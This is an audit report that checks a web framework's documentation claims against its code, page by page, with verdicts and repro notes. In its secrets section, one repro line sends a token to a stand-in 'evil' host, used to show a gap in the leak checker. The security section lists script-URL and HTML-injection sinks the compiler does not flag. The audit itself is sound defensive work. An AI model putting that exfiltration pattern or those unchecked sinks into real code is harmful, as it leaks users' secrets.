| L393 Angular `--map` "took 20–54 ms on the apps above" | `benchmarks/migrate/angular-*.json` `ms.map`: 20, 43, 41 | STALE | the recorded range is 20–43 ms |
| L27-31, L77-79 RealWorld React numbers (245/281, 291/303, 293/299; 296/302 with keep-unconverted) | `benchmarks/migrate/realworld-after-tsx.json`: 291/303, 12 left (matches row 2); the other rows aren't recorded in the repo | UNVERIFIABLE | rows 1 and 3 have no artifact to check against |
| L31, L44, L56, L61, L73 internal process language: "(Phase 6)", "(the compiler, D100)", "The owner's three required gaps" | — | STALE | builder-log wording in user docs; D100 points into DECISIONS.md, which isn't user documentation |
## docs/optimization.md

Non-OK: 4

| claim | where in code | verdict | note |
|---|---|---|---|
| L16-22 compiler optimizations: a `const` shown as text is inlined, `class:sel={sel === r.id}` in a `{for}` row becomes one `selector`, a `state` nothing writes becomes a constant folded into the template, a single-read `derived` is inlined | `scratch-B/opt.qx` compiled: `<u>5</u>` in the template (`k` folded), `const _sel$1 = selector(() => sel())`, `insert(_i$1, () => (sel() * 2))` (derived inlined) | OK | |
| L21 static props from every call site | `packages/toolchain/src/profile.js:31` (`static-props` decision), `CompileOptions.staticProps` (`packages/compiler/src/context.ts`) | OK | |
| L40-41 every `qat compress` decision is in `dist/report.json` under `decisions`; `--analyze` prints them | `packages/toolchain/src/compress.js:787-790`; `bundle/gate.js:75`; printed by `bundle/report.js:253-255` | OK | |
| L46 `qat dev --count` → `qat.profile.json (git-ignored)` | `dev.js:79` writes `<root>/qat.profile.json`; `init.js:39` `.gitignore` = `node_modules dist env.d.ts glob.d.ts remotes.d.ts src/routes.d.ts .env.local .env.*.local`; `templates/*/_gitignore` don't list it either | WRONG | nothing git-ignores it. Repro: `qat init app && cat app/.gitignore` has no `qat.profile.json` |
| L51-52 a profile counts "signal writes" | `toolchain/src/client/count.js:6` sends only `visits`, `transitions`, `components`; `dev.js:77-96` `addCounts` never fills `p.signals` | WRONG | `signals` in a dev profile is always `{}` |
| L60-61 `--suggest` lists "signals never written" | `profile.js:79` reads `profile.signals`, which `--count` never fills (above); what it does list is states nothing writes (static analysis, `profile.js:71`) | WRONG | the profile-based "never written" suggestion can't fire from a `qat dev --count` profile |
| L46-48 `qat dev --count`, `qat compress --profile`, `qat check --suggest` | `cli.js:191,196,197` accept them | MISSING-LIMIT | none of the three flags is in `qat --help` (`cli.js` help text), so this page is the only place they're documented |
| L53-58 `--profile` proposals: prefetch, lazy-visible, merge; proposed, not applied | `profile.js:43,48,52` (`applied: false`) | OK | |
| L65-67 `static(() => expr)` runs at build | `CompileOptions.statics` (`context.ts`), `toolchain/src/static-eval.js` | OK | |
| L68-72 `derived(chain, { incremental: true })`, 500-element threshold | `qat/src/incremental.ts:35`; compiler `macros.ts:745` | OK | the 0.02 ms figure is UNVERIFIABLE (same as reactivity.md) |
| L73-75 `store({ cold: true })`, "kept pages do not go cold yet" | `qat/cold` export; docs/state.md:80-98 | OK | |
| L82-83 test `packages/toolchain/test/no-network.test.ts` | file exists | OK | |
## docs/reactivity.md

Non-OK: 2

Snippets compiled with `reports/14-d/docs-audit/scratch-B/snip.mjs` (compiler `compile()`), deep-state rules executed against `packages/qat/dist` in `scratch-B/deep-rules.mjs`.

| claim | where in code | verdict | note |
|---|---|---|---|
| L11-18 primitives table: `state`→`signal`, `derived`→`computed`, `watch(a, fn)`→`watch(() => a, fn)`, `mount`→`onMount`, `unmount`→`onCleanup` | compiled output of every snippet (e.g. `search.qx`: `watch(() => query(), …)`); `packages/qat/src/index.ts` exports | OK | |
| L20-22 an arrow in `derived`/`watch` is `QX-ARROW-SOURCE` with a fix-it | `scratch-B/r1.qx` → `error QX-ARROW-SOURCE 5:19` (derived), `6:9` (watch) | OK | |
| L38-46 closure rule example; passing `count` as an argument passes its value | snippet L38 compiles; compiler warns `QX-REACTIVE-ARG 7:7 \`count\` is passed to \`track\` by value` | OK | the warning the user sees isn't mentioned on the page |
| L69-72 deep = plain objects/arrays/Map/Set (not subclasses); frozen never proxied; Map/Set need `qat/deep/collections` | `deep-rules.mjs`: Map not proxied before `import 'qat/deep/collections'`, proxied after; `class Sub extends Map` not proxied; frozen object returned as is | OK | |
| L73-75 proxies cached, `raw(p)` | `deep-rules.mjs`: `p().child === p().child` true; `raw` exported from `qat/deep` (`packages/qat/src/deep.ts:3`) | OK | |
| L78-80 array methods notify once at end of call; calling them in an effect doesn't subscribe | `deep-rules.mjs`: `splice` → 1 effect run; `push` inside an effect → effect not re-run by a later `push` | OK | |
| L81-84 iteration re-runs on add/remove/replace | `deep-rules.mjs`: `for…of` effect re-runs when `it()[1] = {…}`, not on `it()[1].v = 3` | OK | consistent with "replaced" wording |
| L85, L32 `Object.is`-equal write notifies nothing (NaN too) | `deep-rules.mjs` rule6 / NaN → 0 runs | OK | |
| L87-91 a proxy stored inside another is stored plain; writes via `raw` untracked; `JSON.stringify` works | `deep-rules.mjs` rule 8/9/10 | OK | |
| L98-109 typed-empty `state<number\|null>(null)` is a plain signal with no `qat/deep`; object type / untyped writes go through `deep()` | `scratch-B/r2.qx` compiled: `n.set(1)`, `user.set(deep({…}))`, `picked.set(deep({…}))`, `rows.set([1])` | OK | |
| L110-113 "select row 1.2–1.5× slower than Solid, bundle 1.4 kB larger … 0.8× Solid" | no benchmark result in the code users get | UNVERIFIABLE | numbers from a past benchmark run, no pointer to where to re-run it |
| L119, L125 `shallow<Row[]>([])` = plain signal, never proxied | `snip` L118 output: `rows` has no `deep(...)` (`tags` does) | OK | |
| L142-158 lifecycle guarantees 1-10, "each guarantee is a test in packages/qat/test/lifecycle.test.ts" | `packages/qat/test/lifecycle.test.ts` has a `describe` per §5.1-§5.10 (27 tests) | OK | the test file is in the repo, not in the published package |
| L164-166 `chunked(list, n)` | `packages/qat/src/schedule.ts:65`; `{for (const row of chunked(big, 500))}` compiles | OK | "< 8 ms per task vs ~30 ms": UNVERIFIABLE timing |
| L172-175 `<VirtualList>`: `role="list"` named by `label`, focusable, rows with `aria-posinset`/`aria-setsize` | `packages/ui/components/virtual-list.qx:30-33` | OK | |
| L183-193 Report example with `{ incremental: true }` | compiles with 0 diagnostics to `incremental(() => rows(), …)` from `qat/collections/delta` | OK | |
| L196-198 `sortBy`, `groupBy`, `sum`, `count`, `avg` from `qat/collections` | `packages/qat/src/collections.ts:11-49` | OK | |
| L201-202, L229 delta mode threshold 500 elements | `packages/qat/src/incremental.ts:35` `MIN = 500`; `packages/compiler/src/macros.ts:745-775` | OK | |
| L213 "a scan of √n records" | `incremental.ts:159` `B = Math.ceil(Math.sqrt(len))` | OK | |
| L220 "one price change about 0.02 ms against 3–6 ms" | no benchmark in user code | UNVERIFIABLE | |
| L235-238 `QX-INCREMENTAL-MISMATCH` in dev, none in a build | `packages/compiler/src/diagnostics.ts:89`; `packages/qat/src/incremental.ts:21` | OK | |
| L240-242 `qat check --suggest` lists unproved chains with the reason; `QX-INCREMENTAL-UNPROVED` when asked for | `scratch-B/sug`: `incremental src/r1.qx:7 late left as written: \`(r) => r.at < Date.now()\` reads the clock`; compile warns `QX-INCREMENTAL-UNPROVED 7:14` | OK | `--suggest` is in `COMMANDS.check.flags` (`cli.js:191`) but missing from `qat --help` |
| L246-255 `watch(query, fn, { debounce: 300 })` | compiles to `watch` from `qat/schedule` (`schedule.ts:77`) | OK | |
| L257 `effect` takes no options | `effect(fn, { debounce: 3 })` → `error QX-MACRO-ARGS` | OK | |
| L262-266 handler errors go to `onError`, `report` from `qat` | `packages/qat/src/index.ts:14-15` (`onError`, `handleError as report`) | OK | |
| L273-297 Ticker / Chat stream examples | both compile; Ticker 0 diagnostics, Chat 0 | OK | |
## docs/router.md

Non-OK: 7

| claim | where in code | verdict | note |
|---|---|---|---|
| `page('./pages/home.qx')` string specifiers become split points (router itself takes a loader fn) (router.md:5-28) | compiler/src/routes.ts:9-11, :305 (`() => import(…)`); router/src/index.ts:112 | OK | The doc table compiles, and `qat check` passes on a scratch app (scratch-D/app). |
| Loads of the chain run in parallel; `parent()` for the layout's data; superseded nav aborted (:74-76) | router/src/index.ts:215-220 (`prepare`), :236-239, :270 | OK | |
| `throw redirect()` / `notFound()`; `catch` resolution route → layout → router (:77-80) | index.ts:274-283 | OK | |
| `keep: true` ≡ `{ max: 5 }`, keyed by `key(params)` (default path+query), LRU (:138-140) | index.ts:245, :320-326 | OK | |
| `query('page', 1)` returns numbers; writing replaces the history entry (:151-156) | index.ts:144-160 | OK | |
| Typed routes: `routes.d.ts` with `to.users.detail({ id })`; `<a href="/userz/7">` is a type error (:160-173) | compiler/src/routes.ts:379; written by `qat check` | OK | Repro: scratch-D/app/src/nav.qx → `TS2322 Type '"/userz/7"' is not assignable to type '"/" \| "/users" \| …'`. |
| Examples compile (detail.qx, shell.qx, products.qx, nav.qx) | compiler `compile()` | OK | products.qx gets a `QX-A11Y-LABEL` warning (its `<input>` has no label). |
| "the router has no separate live region (it does not fit its 2.7 kB budget)" (:121-122) | router/src/index.ts:211-212, :299, :368-370 | WRONG | The router appends `<p aria-live=polite>` to `body` and writes `document.title` into it after each client navigation. |
| "2.7 kB budget" (:122) | package.json size-limit `@qat/router` limit "2.9 kB"; measured 2876 B | STALE | The budget is 2.9 kB, and the router is already at 2.88 kB. |
| `routes.onNavigate((from, to) => …)` "runs before each navigation, and returning `false` cancels it (unsaved changes)" (:123-124) | index.ts:234 `if (mode) for (const h of hooks) …` | MISSING-LIMIT | The hooks are skipped for back/forward (popstate calls `go(at())` with mode undefined, :373) and for the first render. So Back is never cancelled, and an "unsaved changes" guard does not cover it. |
| Focus goes to "the new page's `[autofocus]` element or its `<h1>`, else … the deepest `<qat-outlet>`" (:116-118) | index.ts:296 `querySelectorAll('a[href],body,qat-outlet,h1,[autofocus]')`, the last match wins | WRONG | There is no priority. Focus goes to whichever of `[autofocus]`, `h1` or `qat-outlet` comes last in document order. A page whose `<input autofocus>` comes before its `<h1>` gets the `<h1>` focused. |
| `@qat/router/speculate` "(1.4 kB)" (:134) | size-limit: 1456 B (limit 1.5 kB) | STALE | It is 1.46 kB, so "1.5 kB" is the honest rounding. |
| "links do it themselves: modules when a link enters the viewport, modules and loads on hover" (:125-126) | index.ts:344 `r._chain.some((d) => d._o.prefetch === false \|\| d._g)` | MISSING-LIMIT | A guarded route (`guard(…)`) is never hover-prefetched (neither modules nor loads). That is reasonable, but the page does not say so. |
| Typed routes are checked by `qat check` (:160) | toolchain check; `--no-types` | MISSING-LIMIT | `qat check --no-types` neither writes `routes.d.ts` nor reports a link to no route: the check is TypeScript only (scratch-D/app: 0 diagnostics with `--no-types`). |
## docs/runtime.md

Non-OK: 5

All 38 ```js examples were run twice: by the repo's own `scripts/test/docs.test.ts` (against `packages/qat/src`, 39/39 pass) and by scratch-A/runtime-dist.test.ts against the **built** entries named in `packages/qat/package.json` exports (38/38 pass).

| claim | where in code | verdict | note |
|---|---|---|---|
| `signal/computed/effect/watch/batch/untrack/root/u/SIG` semantics as shown (runtime.md:14-133) | `packages/qat/src/reactive.ts`; examples pass on dist | OK | |
| `onError(handler)`; `render(fn, root, { onError })` (runtime.md:169-172) | `packages/qat/src/render.ts:11` `render(fn, container, options?: { onError? })` | OK | |
| `on(el, event, fn, options?)`: delegated unless `options` given (runtime.md:312-316) | `packages/qat/src/events.ts:16-31` (`DELEGATED.test(name) && !options`) | OK | |
| `{catch (err, retry)}` → `tryCatch(tryFn, catchFn(err, retry))` (runtime.md:407-412) | compiled scratch-A/try.qx: `tryCatch(() => …, (err, retry) => …)`, `err().name` | OK | SPEC's `{catch (err)}` form extended with `retry`; works |
| `define(tag, Comp, { shadow?, props? })` (runtime.md:471) | `packages/qat/src/define.ts:5-24` `DefineOptions { shadow?, props? }` | OK | |
| `scenario` API `of/mutate(target, apply, commit)/diff/commit/discard`, `scoped`, `within`, `Compare` (runtime.md:646-653) | `packages/qat/src/scenario.ts:42-56,202-227` | OK | |
| `qat/sync` `shared(initial, { room })`, `room(doc)` with `status`, `pending`, `present`, `others`, `me`; `replica` (runtime.md:599-604) | `packages/qat/src/sync.ts:36-64,164,355-358` | OK | |
| "Every example below is executed by `scripts/test/docs.test.ts`" (runtime.md:4) | the test only collects ```` ```js ```` fences; the `qat/sync` example (runtime.md:607-613) is ```` ```jsx ```` | MISSING-LIMIT | that one example is never run (it needs a relay); the sentence overstates coverage. The test also runs against `src/`, not the shipped `dist/` (dist passes too) |
| Entry points: "`qat` … and `qat/deep` … `qat/keep`" (runtime.md:7-9) | exports also include `qat/schedule`, `qat/version`, `qat/version/live`, `qat/sync`, `qat/live`, `qat/live/ws`, `qat/secret`, `qat/scenario` — all documented further down this page — plus `qat/events`, `qat/i18n`, `qat/cold`, `qat/collections`, `qat/collections/delta`, `qat/invariant` | STALE | the intro list stops at the Phase-1 entries |
| "whole package ≤ 6.1 kB" (runtime.md:10) | size-limit "qat package, all entry points": limit 6.5 kB, measured 6,486 B | STALE | |
| `keepBranch` "moves into `@qat/router` in Phase 3" (runtime.md:377) | still `qat/keep` (`packages/qat/src/keep.ts:14`); `@qat/router` has no `keepBranch` | STALE | future-tense note from Phase 1, never happened |
| `qat/sync` "opt-in, 2.2 kB with its CRDT" (runtime.md:602) | size-limit "qat/sync (… its CRDT included …)": 2,631 B | STALE | ~20% over the stated size |
| Sizes `qat/version` 399 B, `version/live` 2.4 kB, `qat/live` 499 B, `live/ws` 160 B, `secret` 198 B, `scenario` 1.7 kB (runtime.md:569,581,619-621,633,648) | size-limit: 392, 2,386, 499, 167, 198, 1,665 B | OK | within a few bytes (live/ws 167 vs 160) |
| `css(id, text)` adds a constructed stylesheet (runtime.md:668-676) | `packages/qat/src/style.ts`; example passes | OK | |
## docs/scale.md

Non-OK: 3

| claim | where in code | verdict | note |
|---|---|---|---|
| Generator and scripts in `benchmarks/scale` (`generate.js --ssr`, `compress.mjs`, `measure-ssr.js`) (:5, :49, :132) | benchmarks/scale/{generate.js,compress.mjs,measure-ssr.js} | OK | `generate.js` accepts `--ssr`. |
| Content addressing: a leaf edit redownloads 1 file, 1.4 kB = 0.11 %; index.html 81 kB (:58-63) | benchmarks/scale/results/phase-8-a1.json (`redownload: 1449`, `percent: 0.11`, `indexHtml: 81282`) | OK | |
| Incremental: clean 3.00 s, nothing changed 0.39 s, one leaf 0.41 s (:72-76) | phase-8-a1.json `incremental` (3000 / 390 / 410 ms) | OK | |
| Seeds `/big` 200,323 B, `/big/fixed` 200,336 B, `/big/async` 9,672 B (+190,661 streamed) (:177-179) | results/phase-8-ssr.json | OK | |
| `qat dev --https`, `--force`; worker pool; `node_modules/.qat/transform` cache (:24-39) | cli.js COMMANDS dev flags; toolchain/src/compile-pool.js:22 | OK | `QX-RESUME-LARGE-SEED`, `QX-RESUME-STRUCTURE` and `stream: 'deferred'` exist (compiler diagnostics.ts:178-180; load/src/index.ts:39). |
| "a generated app of 103,472 lines in 1,308 files" (:3) | results/phase-5.json `app: { files: 1310, lines: 104495 }` | WRONG | The recorded run behind the headline table measured a different app size. |
| Headline table: dev 12 ms, HMR 18/38 ms, compress 2.8 s, check 11.1 s, completion 98 ms (:9-14) | results/phase-5.json, phase-5-vscode.json | STALE | These are Phase 5 numbers, many phases and toolchain changes ago. On the same page, the Phase 8 clean `compress` is 3.00 s (3.17 s when first measured), against 2.8 s in the headline. Nothing says the table predates the later sections. |
| All timing figures (:9-195) | — | UNVERIFIABLE | Not re-run (1,000-route app; an 11-core laptop is cited). The values match the result files where I checked. |
## docs/secrets.md

Non-OK: 2

| claim | where in code | verdict | note |
|---|---|---|---|
| The sink codes and severities: 8 errors, `QX-SECRET-ESCAPES-UNCHECKED` a warning (error with `--strict-secrets`), `QX-SECRET-REVEALED` info (:23-24, :49-64) | compiler/src/diagnostics.ts:160-169; CLI `check --strict-secrets` | OK | |
| A flow is reported with its path, e.g. `card → build() → payload → fetch()` (:46-47) | `qat check` on scratch-D/sec | OK | Output: `QX-SECRET-TO-SERVER \`token → build() → fetch()\``, `token → x → fetch()` (through a module variable), `token → t → fetch()` (through `.then`), `token → m → fetch()` (through a Map), `token → <a href>` (IN-URL), `token → console.log()` (LOGGED), `token → localStorage.setItem()` (IN-STORAGE), `token → document.cookie`, `new WebSocket()`, `window.open()`, `location.href`. |
| Markup may show it: `{token}`, `title={token}` (:44) | scratch-D/sec/src/t.qx: no diagnostic for these | OK | |
| Run time: prints/serializes/spreads as `[secret]`; `JSON.stringify({ card })` → `'{"card":"[secret]"}'`; `reveal(card).number` (:82, :90-97) | qat/src/secret.ts:29-33; scratch-D/secret.mjs | OK | Output matches: `{"card":"[secret]"}`, `4111 1111 1111 1111`, `x[secret]`. |
| "What you read from it is the value's own: `s.length`, `s.title`, `s.map(…)`" (:81) | secret.ts:29 Proxy over the handler object `H` with no `has` trap | WRONG | Array methods that check `HasProperty` see none of the elements. Repro (scratch-D/secret-array.mjs): `secret([1,2,3]).map(x => x*2)` → `[ <3 empty items> ]`; `forEach` calls its callback 0 times; `filter(() => true)` → `[]`. Only `length`, `find` and `includes` work. |
| Verification "does not miss one" (:75); `src`/`href` are QX-SECRET-IN-URL sinks (:55) | `qat check` on scratch-D/sec/src/more.js | WRONG | No diagnostic at all for `const img = new Image(); img.src = '/i?' + token` (a request carrying the secret) or for `script.src = 'https://evil/?' + token`. `a.href = '/y/' + token` is reported only as `QX-SECRET-ESCAPES-UNCHECKED` (a warning, via `document.body.append`), not as IN-URL. DOM property sinks set from plain JS are missed. |
## docs/security.md

Non-OK: 2

| claim | where in code | verdict | note |
|---|---|---|---|
| Payload test through every binding in `packages/compiler/test/corpus/security.test.ts` (security.md:14-16) | file exists | OK | |
| `innerHTML={…}` with data is a `QX-HTML` warning (security.md:26-27) | compile of `<p innerHTML={html} />` → `QX-HTML` warning "inserts markup as it is, unescaped" | OK | scratch-A/sec.qx |
| `javascript:`/`vbscript:` URLs in `href src action formaction poster cite xlink:href` from data become `about:blank#blocked`, incl. mixed case, leading spaces, control chars, tabs/newlines (security.md:36-40) | `packages/compiler/src/jsx.ts:37` `URL_ATTRS`; emitted `_url$` strips `[\u0000- ]` then tests `/^(javascript|vbscript):/i` | OK | |
| The check is compiled in; runtime `attr()` is not checked (security.md:42-43) | `_url$` helper emitted per module; `packages/qat/src` has none | OK | |
| Static `style="…"` never an inline style attribute (security.md:47-48) | compile: `_div$1.style.cssText = 'color:red'` (CSSOM), not in the template HTML | OK | |
| `dist/csp.json` with hashes, `object-src 'none'`, no `unsafe-*`, nonce variant; `dist/audit.json` (security.md:49-52) | built examples/shop: policy `default-src 'self'; script-src 'self' 'sha256-…'; … object-src 'none'`, `nonce.policy` with `__QAT_CSP_NONCE__`; `audit.json` written (`compress.js:711`); no `eval`/`new Function` in any chunk | OK | |
| "One way to insert HTML: `innerHTML`" — "It is the only way to do that" (security.md:18-27) | `<iframe srcdoc={html}>` compiles to `attr(_iframe$1, 'srcdoc', () => props.html)` with **no diagnostic** | MISSING-LIMIT | `srcdoc` inserts a whole document (scripts run, same origin unless `sandbox`), so markup from data has a second, unflagged way in. Repro: scratch-A/sec3.qx → `DIAG []` |
| URL sinks list is complete for "URLs from data cannot be script" (security.md:36-37) | `URL_ATTRS` lacks `data` (`<object data>`), `srcdoc`, `ping`; `secrets.ts:82` has a wider list | MISSING-LIMIT | `<object data={u}>` compiles to plain `attr(…,'data',…)` with no `_url$`; the doc lists the covered attributes exactly but does not say others (`object data`, `embed`, `iframe srcdoc`) are unchecked |
| Only `PUBLIC_` variables reach the browser; a private one is a compile error (security.md:55-56) | `packages/compiler/src/env.ts:2-3,33` (`QX-ENV-PRIVATE`) | OK | |
## docs/server.md

Non-OK: 1 (MISSING-LIMIT 1; UNVERIFIABLE 2)

Run: `qat compress examples/ssr --out reports/14-d/docs-audit/scratch-C/dist-ssr`, then `scratch-C/ssr-handler.mjs` (imports `dist/server/entry.mjs`, renders `/users/1`, asks a delta for `/users/2` and for an error page).

| claim | where in code | verdict | note |
|---|---|---|---|
| server.md:20-26 modes `client` (default), `server`, `static`, `island`, `auto` | compiler/src/routes.ts:38; router/src/index.ts:51-58 | OK | `PageOptions.mode` and `RENDER_MODES` match. |
| server.md:28-30 `QAT_MODE` default for routes without `mode`, for `compress` and `check` | toolchain/src/cli.js:641; compiler/src/routes.ts:42 | OK | |
| server.md:31 `store.scoped`; `throw redirect()`, `notFound()` | store/src/index.ts:111-113; router/src/index.ts:121-123 | OK | Exported. (Where `redirect`/`notFound` come from — `@qat/router` — is not said; minor.) |
| server.md:53-56 'auto' picks recorded in `dist/report.json` `decisions` | toolchain/src/compress.js:787-790 | OK | |
| server.md:54 island cost 783 B more JS than server on admin's orders page | — | UNVERIFIABLE | A measurement; not re-run. |
| server.md:70-78 `cache: 'static' / '5m' / 'user'`, `then: 'user'`, `stream: 'critical' / 'deferred'`; streamed values as `<script type="qat/data">` | load/src/index.ts:35-39; server/src/render.ts:30; server/src/document.ts:60 | OK | `'user'` is left to the browser only on a `'static'` route (render.ts:30), as written. |
| server.md:89-96 `QX-SEO-CLIENT-ONLY`, `QX-RESUME-STRUCTURE`, `QX-RESUME-LARGE-SEED` over 50 kB | compiler diagnostics.ts:178-180; server/src/seeds.ts:15 | OK | `SEED_MAX = 50_000`. |
| server.md:94-96 "send less, stream it, or leave per-user data to the browser" | server/src/seeds.ts:65; render.ts:30 | MISSING-LIMIT | The warning's remedy text says "leave per-user data to the browser (`cache: 'user'`)", but on a `'server'` route `cache: 'user'` is still rendered and seeded per request (render.ts:30 only skips it on `'static'`). The page does not say how to actually leave it to the browser on a server route. |
| server.md:100-111 delta navigation: `Accept: application/qat-delta`, about 260 bytes `/users/1` → `/users/2`, 204 for an error, `private, no-store` | server/src/delta.ts:42, 148, 164 | OK | Ran: delta 200 `application/qat-delta+json`, `private, no-store`, 272 bytes; `/users/broken` → 204. |
| server.md:117-125 `dist/server/entry.mjs` exports `handler`, `routes.json`, `pages/`, `cache.json` | toolchain/src/server-build.js:7-8, 243, 317 | OK | `entry.mjs` exports `handler` (plus `createHandler, dumpCache, entries, options, routes, shell`); `/users/1` → 200 HTML with `qat/state`. `pages/` and `cache.json` appear only when there are static routes/loads (none in examples/ssr). |
| server.md:134-141 adapters `node`, `edge` (`_worker.js`, `server/fetch.mjs`), `edge-cloudflare` (`nodejs_compat`), `static` | cli.js:108-111; toolchain/src/adapters/ | OK | |
| server.md:146-149 `--static`, `paths: () => [...]`, `qat.site` / `--site` → `sitemap.xml` | router PageOptions.paths (index.ts:72-80); cli.js:197 | OK | |
| server.md:198-200 `ssr: 'fragment'` asks `/__qat/fragment` | server/src/federate.ts:339-350 | OK | |
| server.md:206-212 `qat preview --target edge` notes `QX-EDGE-NO-ALS`, `QX-EDGE-NO-EVAL` | toolchain/src/preview.js:33; cli.js:123-126 | OK | |
| server.md:170-181 each column tested (workerd, vercel-edge, ssr) | examples/workerd, examples/vercel-edge, examples/ssr | UNVERIFIABLE | Examples exist; suites not run here. |
## docs/state.md

Non-OK: 6

| claim | where in code | verdict | note |
|---|---|---|---|
| Actions get the state first and are batched; `persist` hydrates on creation and saves under `qat:<name>` (:58-65) | store/src/index.ts:73-110 | OK | Ran the cart example (scratch-D/store.mjs). Hydrated from localStorage, count 2 → 3 → 4, the effect re-ran once per action, and `qat:cart` was saved. |
| `devtools: true` → `__QAT_DEVTOOLS__.log` and `.stores[name]()` (:66-67) | store/src/index.ts:94-102 | OK | The log had 2 entries and `stores.cart()` returned the snapshot. |
| In `.qx` a store reads like a signal (`cart.count`, `cart.add(p)`, `cart.coupon = 'X'`); in `.ts` `cart.items.set([...])` (:61-63) | compiled output `u(cart).count`, `u(cart).add(...)` | OK | Examples counter.qx, cart-button.qx, panel.qx and search-box.qx compile (search-box gets a `QX-A11Y-LABEL` warning). |
| `@qat/store/version` "(442 B over the store)" (:160) | size-limit: 442 B | OK | |
| `cold: true` = 60 s (:89) | qat/src/cold.ts:147 | OK | A field goes cold after 3 sweeps of `after/2`, so 1–1.5× `after` (cold.ts:174-181). Close enough. |
| "State is deep for plain objects, arrays, Maps and Sets, like `state()`" (:60) | store/src/index.ts:13 imports only `qat/deep`; Map/Set handling is `qat/deep/collections`, which the compiler imports only for a `.qx` `state(new Map…)` (compiler/src/macros.ts:526, :1273) | WRONG | Repro (scratch-D/store.mjs): `store({ state: { tags: new Map() }, actions: { tag(s,k){ s.tags.set(k,1) } } })` plus an effect reading `m.tags().size`. After `m.tag('a')` the effect has run 1 time, not 2: no notification. |
| `persist` saves "the state" (:64-65) | store/src/index.ts:93 (`JSON.parse(JSON.stringify(…))`) | MISSING-LIMIT | Persistence is JSON, so a Map/Set/Date field is lost: `state: { tags: new Map([['a',1]]) }` is saved as `{"tags":{}}`. |
| key `qat:<name>` (:65) | store/src/index.ts:67 (`name ?? 'store'`) | MISSING-LIMIT | `name` is optional. Two unnamed persisted stores share `qat:store` and overwrite each other (repro: the second store's `{"b":2}` replaced the first's). |
| "`qat compress` compares each store with the same store in the builds it keeps" (:151-158) | toolchain/src/versions.js:83-118, :133 | MISSING-LIMIT | Only `export const x = store({ … })` literals in `src/**/*.{js,ts}` are compared (not `.qx`, not unexported ones), and only persisted stores (or every store in a live build). Other changes go unchecked. |
| "`keep` pages do not go cold yet (that needs the router's keep, which is frozen; after Phase 14)" (:128) | — | STALE | Internal roadmap wording. Phase 14 is the current verification phase. |
| "What it saves … is measured in DECISIONS (D292)" (:110) | — | UNVERIFIABLE | Points readers at an internal decision log instead of a number. |
## docs/styling.md

Non-OK: 4

| claim | where in code | verdict | note |
|---|---|---|---|
| Scoped `<style>`: an attribute on the file's elements and the rules' last selectors (:5-7) | compiled scratch-D/ex/styling-1-badge.qx: `<span class="badge" q-1l8sxl>`, `.badge[q-1l8sxl] {…}` | OK | |
| Variants: a string `class:size={v}` → `size-<v>`, replacing the previous; `true` → bare class (:28-29) | qat/src/bind.ts:47-53 | OK | |
| All style forms go through the CSSOM, never a `style` attribute (:30-32) | compiled style.qx: `el.style.cssText = '…'`, `style(el,'color',…)`, `style.setProperty(…)` | OK | |
| `QX-CSS-UNUSED` for a rule no element matches (:46) | compiled style.qx → "`.gone` matches no element of this file" | OK | `QX-UI-FOCUS-REMOVED` exists (compiler/src/diagnostics.ts). |
| `style={{ color, marginTop: 4 }}` "work[s] too" (:30) | compiler/src/jsx.ts:818 emits `setProperty(kebab(k), '4')`; no `px` is added anywhere (qat/src/bind.ts:60-61) | BROKEN-EXAMPLE | Repro: `<p style={{ color: c, marginTop: 4 }}>` compiles to `_p$2.style.setProperty('margin-top', '4')`. Browsers reject a unitless length, so the margin is silently not applied. React users expect `4px`. |
| `QX-CLASS-UNKNOWN` / `QX-TOKEN-UNKNOWN`: `qat check` checks classes and tokens against the file, globals and Tailwind (:36-47) | compiler/src/styles.ts:187-188, :230-231 (`if (project)`) | MISSING-LIMIT | Both checks are silent in a project with no global stylesheet. Repro: scratch-D/cls with only a `.qx` `<style>` → `class="bdage"` and `var(--nope)` not reported. After adding a `<link rel=stylesheet>` to index.html, both are reported. |
| `QX-VARIANT-UNSTYLED` when the value's type is a string union: "(`state<'s' \| 'l'>`, a typed prop)" (:48) | styles.ts:203-210, `typeOfExpr` :262 | WRONG | Works for `state<'s' \| 'l'>` once it is written (warning "Add .size-l"). It does not fire for a typed prop: `({ tone }: { tone: Tone })` with `type Tone = 'info' \| 'warn'` and only `.tone-info` styled → `0 errors, 0 warnings`. The same holds for `props.tone`. |
| "`true` sets the bare `size`" (:29) | bind.ts:49 (`v ? (typeof v == 'string' ? name+'-'+v : name) : ''`) | MISSING-LIMIT | Any truthy non-string sets the bare class: `class:size={2}` sets `size`, not `size-2`. |
## docs/testing.md

Non-OK: 4 (WRONG 1, MISSING-LIMIT 2, STALE 1)

Run: the page's five tests copied verbatim (only import paths changed to point into `examples/shop/src`) into `reports/14-d/docs-audit/scratch-C/shoptest/src/{docs,explore}.test.ts`, run with `qat test reports/14-d/docs-audit/scratch-C/shoptest` → **5 passed**. Also `qat test examples/shop`.

| claim | where in code | verdict | note |
|---|---|---|---|
| testing.md:13-14 "Every test on this page is a file of `examples/shop`, and runs there" | examples/shop (no `*.test.ts` at all) | WRONG | None of `src/components/likes.test.ts`, `src/pages/cart.test.ts`, `src/pages/checkout.test.ts`, `src/ui/input/search.test.ts`, `src/pages/checkout.explore.test.ts` exists (`find examples -name '*.test.ts'` → only `examples/workerd/test/live.test.ts`). Equivalent tests live in `packages/test/test/shop.test.ts` with a different harness (`loadAll`). The tests themselves do pass when written out (see Run). |
| testing.md:7-11 `qat test` runs the app's tests in Vitest, no config | toolchain/src/test.js:16-38 | MISSING-LIMIT | It uses Vitest's default include, so Playwright specs are collected too. Repro: `qat test examples/shop` → `11 failed (11)`, every one an `e2e/*.spec.js` Playwright file ("no tests", `_TestTypeImpl._currentSuite`), exit 1. Every example app with an `e2e/` folder fails `qat test` this way; the page does not say to exclude them or add a `vitest.config`. |
| testing.md:23-35 `render(Likes)`, `r.click`, `toUpdate`, `toRunEffects(1)` | packages/test/src/index.d.ts:14-41, 56-60 | OK | Passed verbatim. |
| testing.md:56-70 cart: removing a line updates exactly `ul.lines`, `.total` | — | OK | Passed. |
| testing.md:74-83 actions table (`click/input/change/keydown/focus/submit/act/settle/resolve/reject/navigate/unmount`, `r.mounted.effects`) | index.d.ts:14-38 | OK | All present with the documented shapes. |
| testing.md:90-107 `render(Checkout, {}, { mock: { api } })`, `r.pending()` = `['api.orders.create']` | — | OK | Passed. |
| testing.md:114-120 `r.sequence()` is a sequence v1 | index.d.ts:37 | OK | `{ $schema, version: 1, start, url, steps, expect }`. |
| testing.md:132 `golden()` limit 64 with a warning | packages/test/src/index.js:342-344 | OK | |
